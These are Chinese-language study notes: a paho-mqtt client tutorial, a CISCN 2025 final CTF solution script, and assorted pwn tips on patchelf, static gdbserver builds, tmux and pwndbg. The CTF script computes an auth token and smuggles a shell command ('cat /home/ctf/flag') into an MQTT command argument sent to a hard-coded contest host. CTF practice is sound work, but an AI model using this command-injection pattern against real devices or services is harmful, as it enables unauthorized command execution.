安装完成后，可以使用以下Python代码验证安装是否成功：

```python
import paho.mqtt.client as mqtt

client = mqtt.Client()
client.connect("localhost")
client.disconnect()
```

如果代码没有抛出异常，说明paho-mqtt库已成功安装。

#### paho-mqtt库的基本使用

接下来，我们将介绍如何使用paho-mqtt库创建MQTT客户端、连接到MQTT代理、发布消息以及订阅主题。

#### 创建MQTT客户端和连接

```python
import paho.mqtt.client as mqtt

client = mqtt.Client("client_id")
client.connect("mqtt.example.com", 1883, 60)
```

#### 发布消息

```python
client.publish("topic/test", "Hello, MQTT!")
```

#### 订阅主题

```python
def on_message(client, userdata, msg):
    print(f"Received message '{msg.payload}' on topic '{msg.topic}' with QoS {msg.qos}")

client.subscribe("topic/test")
client.on_message = on_message
```

#### 事件处理

```python
def on_connect(client, userdata, flags, rc):
    print("Connected with result code "+str(rc))

def on_disconnect(client, userdata, rc):
    print("Disconnected with result code "+str(rc))

client.on_connect = on_connect
client.on_disconnect = on_disconnect
```

通过上述代码，我们创建了一个MQTT客户端，连接到了MQTT代理，并实现了消息的发布和订阅。

#### MQTT应用实例

下面我们将通过一个智能家居系统的示例来展示如何使用paho-mqtt库。假设我们要实现一个远程控制家居灯光的系统。

```python
import paho.mqtt.client as mqtt

# MQTT服务器地址和端口
MQTT_BROKER = "mqtt.example.com"
MQTT_PORT = 1883

# 创建MQTT客户端实例
client = mqtt.Client("light_client")

# 连接到MQTT服务器
def on_connect(client, userdata, flags, rc):
    print("Connected with result code "+str(rc))
    # 订阅灯光控制主题
    client.subscribe("home/light/control")

# 当从服务器接收到消息时的回调函数
def on_message(client, userdata, msg):
    if msg.topic == "home/light/control" and msg.payload == "ON":
        print("Turning on the light")
    elif msg.topic == "home/light/control" and msg.payload == "OFF":
        print("Turning off the light")

# 设置回调函数
client.on_connect = on_connect
client.on_message = on_message

# 连接到MQTT服务器并开始循环
client.connect(MQTT_BROKER, MQTT_PORT, 60)
client.loop_forever()
```

在上面的代码中，我们创建了一个客户端来订阅灯光控制的主题，并定义了当接收到特定消息时如何控制灯光的逻辑。



ciscn2025final mqtt的脚本

```python
import paho.mqtt.client as mqtt
import time
from json import dumps

broker = '39.96.190.95'
client_id = "python_client"
vin = 'XDGV56EK1R8B3W42B'
hashn = 0
for ch in vin:
    hashn = hashn * 0x1f + ord(ch) #为了鉴权函数
auth = hex(hashn)[-8:] 

def on_connect(client, userdata, flags, rc):
    print(f"Connected with result code {rc}")
    client.subscribe("diag")

def on_message(client, userdata, msg):
    print(f"{msg.topic}: {msg.payload.decode()}")

client = mqtt.Client(client_id)
client.on_connect = on_connect
client.on_message = on_message
client.connect(broker, 36985, 60) #broker是ip,后面的是端口，60是KeepAlive 时间（心跳间隔）
'''
KeepAlive 的作用:
客户端和 Broker 之间约定的 最大空闲时间。
如果在 keepalive 秒内客户端没有发消息，Paho 会自动发一个 PINGREQ（心跳包）。
Broker 要在合理时间内回复 PINGRESP。
如果 Broker 在超时时间内没收到心跳，认为客户端掉线，会断开连接。
'''

cmd = {
    'auth': auth,
    'cmd': 'set_vin',
    'arg': '123456789',
}

#client.loop_start()：
#启动一个后台线程来处理网络事件：
#自动处理 心跳包（PINGREQ/PINGRESP），保持连接。
#自动接收消息，并触发 on_message 回调。
#自动调用 on_connect、on_disconnect 等回调。
client.loop_start()
client.subscribe('diag/resp')
client.publish('diag', dumps(cmd))
time.sleep(1)
cmd['arg'] = '123;cat /home/ctf/flag;'
client.publish('diag', dumps(cmd))
try:
    while True:
        time.sleep(0.5)
except KeyboardInterrupt:
    pass
client.loop_stop()
client.disconnect()
```





# 小技巧

## patch

patch完后右键，patching->apply patch



## patchelf

```shell
patchelf --set-interpreter /path/to/new/ld.so binary_file
patchelf --replace-needed old_libc.so /path/to/new/libc.so binary_file
```





## strlen 利用

strlen 遇到 `\x00` 截止，可以用来绕过对长度的限制





## gdbserver 静态编译

先下载 gdb 的源码 [Index of /gnu/gdb](https://ftp.gnu.org/gnu/gdb/)

然后解压：

```shell
tar zxvf xxx.tar.gz
```



因为gdb允许把编译配置和编译结果放到任意的目录，因此可以在gdb目录之外建立一个专门放编译文件的目录。

所以可以执行以下指令

```shell
#/path/gdbversion/configure --host target-archtecture --prefix target_path_to_gdbserver
/mnt/e/PWN/tools/gdbsrc/gdb-12.1/configure --host=arm-linux-gnueabi  --prefix=/mnt/e/PWN/tools/gdbsrc/arm-gdb --disable-gdb
```



在make前需要先在目标目录的 Makefile 中修改下面内容

```makefile
CFLAGS = -g -O2
CXXFLAGS = -g -O2
#gdb 低版本
CPPFLAGS =
#gdb 高版本
CXXFLAGS_FOR_BUILD = 
```

改为

````makefile
CFLAGS = -g -O2 -static
CXXFLAGS = -g -O2 -static
#gdb 低版本
CPPFLAGS = -static
#gdb 高版本
CXXFLAGS_FOR_BUILD = -static
````



然后就可以

```shell
make
make install
```







## tmux

````shell
#上下分离终端 ctrl+b "
#上下分离终端 ctrl+b %
#切换光标 ctrl+b 光标
#杀死终端 exit | crtl+b x

````





## pwndbg 添加结构体

````
cymbol 
````

